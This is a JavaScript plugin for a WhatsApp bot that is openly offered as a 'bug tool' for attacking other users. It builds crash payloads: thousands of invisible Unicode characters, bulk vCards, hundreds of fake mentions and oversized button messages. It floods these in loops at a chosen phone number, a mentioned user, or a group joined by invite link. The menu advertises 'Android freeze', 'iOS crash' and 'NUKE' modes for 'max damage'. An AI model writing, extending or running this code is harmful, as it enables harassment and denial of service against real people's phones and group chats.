/**
 * ═══════════════════════════════════════════════════════════
 *  🐛 BUG.JS — ARSLAN MDX Bug Tool v6.0
 *  ESM | ctx-based | Premium UI | Auto-target | 12 methods
 * ═══════════════════════════════════════════════════════════
 */

import { delay } from "@whiskeysockets/baileys";
import { logger } from "../utils/logger.js";

// logger shorthands mapped to actual methods
const log = {
  bug: (...a) => logger.info(...a),
  ok:  (...a) => logger.success(...a),
  err: (...a) => logger.error(...a),
};

// ════════════════════════════════════════════════════════════
//  COOLDOWN
// ════════════════════════════════════════════════════════════
const cooldowns = new Map();
const COOLDOWN_MS = 3000;

function checkCooldown(id) {
  const now = Date.now();
  if (cooldowns.has(id)) {
    const diff = now - cooldowns.get(id);
    if (diff < COOLDOWN_MS) return Math.ceil((COOLDOWN_MS - diff) / 1000);
  }
  cooldowns.set(id, now);
  return 0;
}

// ════════════════════════════════════════════════════════════
//  PAYLOAD GENERATORS
// ════════════════════════════════════════════════════════════

// 1. Unicode crash — 9999 invisible chars from pool of 24
const POOL = [
  "​","‌","‍","⁠","﻿","­",
  "᠎","͏","ᅟ","ᅠ","឴","឵",
  "ㅤ","\u0000","‎","‏","‪","‬",
  " "," ","⁪","⁫","⁬","⁭",
];
const crashStr = (n = 9999) =>
  Array.from({ length: n }, (_, i) => POOL[i % POOL.length]).join("");

// 2. VCard flood — 250 contacts
const vcardBulk = (n = 250) =>
  Array.from({ length: n }, (_, i) => ({
    vcard: [
      "BEGIN:VCARD", "VERSION:3.0",
      `FN:ARSLAN_${String(i).padStart(4, "0")}`,
      "ORG:ArslaTechs Bug;",
      `TEL;type=CELL;waid=923${String(i).padStart(9,"0")}:+923${String(i).padStart(9,"0")}`,
      "END:VCARD",
    ].join("\n"),
    displayName: `ARSLAN_${String(i).padStart(4, "0")}`,
  }));

// 3. Fake mention jids — 512
const fakeJids = (n = 512) =>
  Array.from({ length: n }, (_, i) =>
    `923${String(i).padStart(9, "0")}@s.whatsapp.net`
  );

// 4. Poll — 20 options
const pollPayload = () => ({
  poll: {
    name: "⚡ ARSLAN MDX — ArslaTechs",
    values: Array.from({ length: 20 }, (_, i) => `BUG_${String(i).padStart(2, "0")}`),
    selectableCount: 20,
  },
});

// 5. Location spam — random Lahore coords
const locPayload = () => ({
  location: {
    degreesLatitude:  31.5204 + Math.random() * 0.05,
    degreesLongitude: 74.3587 + Math.random() * 0.05,
    name: "⚡ ARSLAN MDX",
    address: "Lahore, Pakistan",
  },
});

// 6. Blank sticker (1×1 WebP)
const blankWebp = Buffer.from(
  "UklGRlYAAABXRUJQVlA4IEoAAADQAQCdASoBAAEAAUAmJZQCdAEO/gHOAAD++P///////////////////////wA=",
  "base64"
);

// 7. Button crash — 20 unsupported buttons
const buttonCrash = () => ({
  viewOnceMessage: {
    message: {
      buttonsMessage: {
        contentText: "⚡ ARSLAN MDX",
        footerText: "ArslaTechs",
        buttons: Array.from({ length: 20 }, (_, i) => ({
          buttonId: `btn_${i}`,
          buttonText: { displayText: `BUG_${i}` },
          type: 1,
        })),
        headerType: 1,
      },
    },
  },
});

// 8. Reaction emojis
const REACTIONS = ["💀","☠️","🤯","💥","⚡","🔥","❌","⛔","🚫","💣"];

// ════════════════════════════════════════════════════════════
//  SEND HELPERS
// ════════════════════════════════════════════════════════════
const sendCrash = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, { text: crashStr() });
    await delay(200);
  }
};

const sendVcard = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, {
      contacts: { displayName: "⚡ ARSLAN MDX", contacts: vcardBulk(250) },
    });
    await delay(350);
  }
};

const sendMention = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    const jids = fakeJids(512);
    await sock.sendMessage(jid, {
      text: jids.map(j => "@" + j.split("@")[0]).join(" "),
      mentions: jids,
    });
    await delay(350);
  }
};

const sendPoll = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, pollPayload());
    await delay(250);
  }
};

const sendLoc = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, locPayload());
    await delay(150);
  }
};

const sendSticker = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, {
      sticker: blankWebp,
      mimetype: "image/webp",
      isAnimated: false,
    });
    await delay(250);
  }
};

const sendButton = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, { ...buttonCrash() });
    await delay(250);
  }
};

const sendReact = async (sock, jid, msgKey, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, {
      react: { text: REACTIONS[i % REACTIONS.length], key: msgKey },
    });
    await delay(80);
  }
};

// ════════════════════════════════════════════════════════════
//  PREMIUM UI
// ════════════════════════════════════════════════════════════
const D = "─────────────────────";
const F = `\n> 💫 _Powered By *ARSLAN MD* | ArslaTechs_ 💫`;

const helpMenu = (prefix) =>
`╔══════════════════════╗
║  ⚡ *ARSLAN MDX BUG TOOL* ⚡  ║
╚══════════════════════╝

> 🔴 *CRASH ATTACKS*
> ${D}
> 🧨 \`${prefix}bug crash\` — Unicode 9999 char crash
> 📇 \`${prefix}bug vcard\` — 250 VCard contact flood
> 👥 \`${prefix}bug mention\` — 512 fake mentions
> 🗳️ \`${prefix}bug poll\` — 20-option poll flood
> 📍 \`${prefix}bug loc\` — Location spam
> 🖼️ \`${prefix}bug sticker\` — Blank sticker spam
> 🔘 \`${prefix}bug button\` — Button crash
> 💢 \`${prefix}bug react\` — Rapid reaction flood

> 🟡 *COMBO ATTACKS*
> ${D}
> 🥶 \`${prefix}bug freeze\` — Android freeze combo
> 🍎 \`${prefix}bug ios\` — iPhone crash combo
> 👥 \`${prefix}bug group\` — Group crash attack

> 🔴 *NUKE*
> ${D}
> 💥 \`${prefix}bug nuke\` — ALL attacks combined!

> ⚙️ *USAGE*
> ${D}
> • \`${prefix}bug crash\` → targets sender
> • \`${prefix}bug crash @tag\` → mentions someone
> • \`${prefix}bug crash 923xxxxxxxx\` → by number
> • Reply karo kisi pe + \`${prefix}bug crash\`
> • \`${prefix}bug crash @tag 10\` → custom rounds
${F}`;

const attackUI = (method, icon, target, rounds, note) =>
`> ${icon} *${method}*
> ${D}
> 🎯 *Target:* \`${target}\`
> 🔁 *Rounds:* ${rounds}
> ⚡ *Status:* Launching...
> 📌 ${note}
${F}`;

const doneUI = (method, icon, target, rounds) =>
`> ${icon} *${method} — DONE!*
> ${D}
> 🎯 *Target:* \`${target}\`
> ✅ *Rounds:* ${rounds} completed
> 💣 Attack delivered!
${F}`;

const errUI = (msg) =>
`> ❌ *Error*
> ${D}
> \`${msg}\`
${F}`;

// ════════════════════════════════════════════════════════════
//  COMMAND META
// ════════════════════════════════════════════════════════════
const CMD = {
  crash:   { icon: "🧨", label: "Unicode Crash",   note: "9999 invisible chars/round"    },
  vcard:   { icon: "📇", label: "VCard Flood",      note: "250 contacts/round"            },
  mention: { icon: "👥", label: "Mention Flood",    note: "512 fake jids/round"           },
  poll:    { icon: "🗳️", label: "Poll Flood",       note: "20 options/poll"               },
  loc:     { icon: "📍", label: "Location Spam",    note: "Random Lahore coords"          },
  sticker: { icon: "🖼️", label: "Sticker Spam",     note: "Blank WebP sticker"           },
  button:  { icon: "🔘", label: "Button Crash",     note: "20 unsupported buttons"        },
  react:   { icon: "💢", label: "Reaction Flood",   note: "10 emoji rapid fire"           },
  freeze:  { icon: "🥶", label: "Android Freeze",   note: "Crash + Loc + Sticker combo"  },
  ios:     { icon: "🍎", label: "iOS Crash",        note: "Mention + Crash + VCard combo" },
  nuke:    { icon: "💥", label: "FULL NUKE",        note: "ALL methods — max damage"      },
  group:   { icon: "👥", label: "Group Crash",      note: "Multi-method group attack"     },
};

const DEFAULTS = {
  crash: 10, vcard: 3, mention: 5, poll: 5,
  loc: 10, sticker: 10, button: 5, react: 20,
  freeze: 15, ios: 8, nuke: 3, group: 3,
};

// ════════════════════════════════════════════════════════════
//  RESOLVE TARGET — always has sender fallback
// ════════════════════════════════════════════════════════════
function resolveTarget(ctx) {
  const m = ctx.msg?.message || {};

  // 1. @mention in any message type
  const ctxInfo =
    m.extendedTextMessage?.contextInfo ||
    m.imageMessage?.contextInfo ||
    m.videoMessage?.contextInfo ||
    m.audioMessage?.contextInfo ||
    m.documentMessage?.contextInfo;

  const mentioned = ctxInfo?.mentionedJid;
  if (mentioned?.length) return mentioned[0];

  // 2. quoted message participant
  const quoted = ctxInfo?.participant || ctxInfo?.remoteJid;
  if (quoted && !quoted.endsWith("@g.us")) return quoted;

  // 3. number from args — handles: 923xxxxxxxx, +92 307 xxxxxx, +923xxxxxxxx
  //    WhatsApp splits "+92 307 9046859" into multiple arg tokens, so rejoin
  const args = ctx.args || [];
  const numStr = args
    .slice(1)             // skip sub-command (e.g. "crash")
    .join("")             // rejoin split tokens
    .replace(/[^\d]/g, ""); // strip +, spaces, dashes — digits only

  if (numStr.length >= 7 && numStr.length <= 15) {
    return numStr + "@s.whatsapp.net";
  }

  // also check individual args in case number is one token
  const numArg = args.find(a => /^\d{7,15}$/.test(a));
  if (numArg) return numArg + "@s.whatsapp.net";

  // 4. fallback — sender khud target
  return ctx.sender;
}

// ════════════════════════════════════════════════════════════
//  PLUGIN EXPORT — matches repo loadPlugins() format
// ════════════════════════════════════════════════════════════
export const pluginName = {
  name: "bug",
  aliases: ["bugger", "wa-bug", "wabug"],

  async run(ctx) {
    const { sock, msg, prefix, sender } = ctx;
    const from = msg.key.remoteJid;

    // args already = parts.slice(1) from message.js handler
    const sub = (ctx.args?.[0] || "").toLowerCase().trim();

    // cooldown
    const wait = checkCooldown(sender);
    if (wait) {
      return ctx.reply(
        `> ⏳ *Cooldown Active!*\n> ${D}\n> ${wait} second baad try karo.\n${F}`
      );
    }

    // help / menu
    if (!sub || sub === "menu" || sub === "help") {
      return ctx.reply(helpMenu(prefix));
    }

    // ── GROUP CRASH — special (needs invite link) ──────────────────
    if (sub === "group") {
      const link = (ctx.args || []).find(a => a.includes("chat.whatsapp.com/"));
      const nArg = (ctx.args || []).find(a => /^\d{1,2}$/.test(a));
      const n    = Math.min(parseInt(nArg) || DEFAULTS.group, 10);

      if (!link) {
        return ctx.reply(
          `> 👥 *Group Crash*\n> ${D}\n> Group invite link do:\n> \`${prefix}bug group https://chat.whatsapp.com/xxx [n]\`\n${F}`
        );
      }
      try {
        await ctx.react("⏳");
        const code = link.split("chat.whatsapp.com/")[1].trim();
        const info = await sock.groupGetInviteInfo(code);
        const gJid = info.id;
        log.bug(`group → ${gJid} x${n}`);
        await ctx.reply(attackUI("Group Crash", "👥", info.subject, n, "Multi-method group attack"));
        for (let i = 0; i < n; i++) {
          await sendCrash(sock, gJid, 3);
          await sendVcard(sock, gJid, 1);
          await sendMention(sock, gJid, 2);
          await sendPoll(sock, gJid, 2);
          await delay(400);
        }
        await ctx.react("✅");
        return ctx.reply(doneUI("Group Crash", "👥", info.subject, n));
      } catch (e) {
        log.err("group:", e.message);
        await ctx.react("❌");
        return ctx.reply(errUI(e.message));
      }
    }

    // unknown sub-command → show help
    if (!CMD[sub]) {
      return ctx.reply(helpMenu(prefix));
    }

    // resolve target (always returns something — sender fallback)
    const target = resolveTarget(ctx);
    const display = target.replace("@s.whatsapp.net", "").replace("@g.us", "");

    // round count — last standalone 1-2 digit arg (not part of phone number)
    // skip args that are +92/0092/long number fragments
    const roundArg = (ctx.args || [])
      .slice(1)
      .filter(a => /^\d{1,2}$/.test(a) && parseInt(a) >= 1 && parseInt(a) <= 50)
      .pop();
    const n = Math.min(parseInt(roundArg) || DEFAULTS[sub], 50);

    const { icon, label, note } = CMD[sub];

    try {
      await ctx.react("⏳");
      log.bug(`${sub} → ${target} x${n}`);
      await ctx.reply(attackUI(label, icon, display, n, note));

      switch (sub) {
        case "crash":
          await sendCrash(sock, target, n);
          break;

        case "vcard":
          await sendVcard(sock, target, n);
          break;

        case "mention":
          await sendMention(sock, target, n);
          break;

        case "poll":
          await sendPoll(sock, target, n);
          break;

        case "loc":
          await sendLoc(sock, target, n);
          break;

        case "sticker":
          await sendSticker(sock, target, n);
          break;

        case "button":
          await sendButton(sock, target, n);
          break;

        case "react":
          await sendReact(sock, from, msg.key, n);
          break;

        case "freeze":
          // Android freeze — crash + location + sticker combo
          await sendCrash(sock, target, n);
          await sendLoc(sock, target, 5);
          await sendSticker(sock, target, 3);
          break;

        case "ios":
          // iOS crash — mention + crash + vcard combo
          await sendMention(sock, target, Math.ceil(n / 2));
          await sendCrash(sock, target, Math.ceil(n / 2));
          await sendVcard(sock, target, 2);
          break;

        case "nuke": {
          const r = Math.min(n, 10);
          for (let i = 0; i < r; i++) {
            log.bug(`💥 nuke round ${i + 1}/${r}`);
            await sendCrash(sock, target, 5);
            await sendVcard(sock, target, 1);
            await sendMention(sock, target, 2);
            await sendPoll(sock, target, 2);
            await sendLoc(sock, target, 3);
            await sendSticker(sock, target, 2);
            await sendButton(sock, target, 2);
            await sendReact(sock, from, msg.key, 10);
            await delay(500);
          }
          break;
        }
      }

      await ctx.react("✅");
      await ctx.reply(doneUI(label, icon, display, n));
      log.ok(`${sub} done → ${target}`);

    } catch (e) {
      log.err(`bug ${sub}:`, e.message);
      await ctx.react("❌");
      await ctx.reply(errUI(e.message));
    }
  },
};
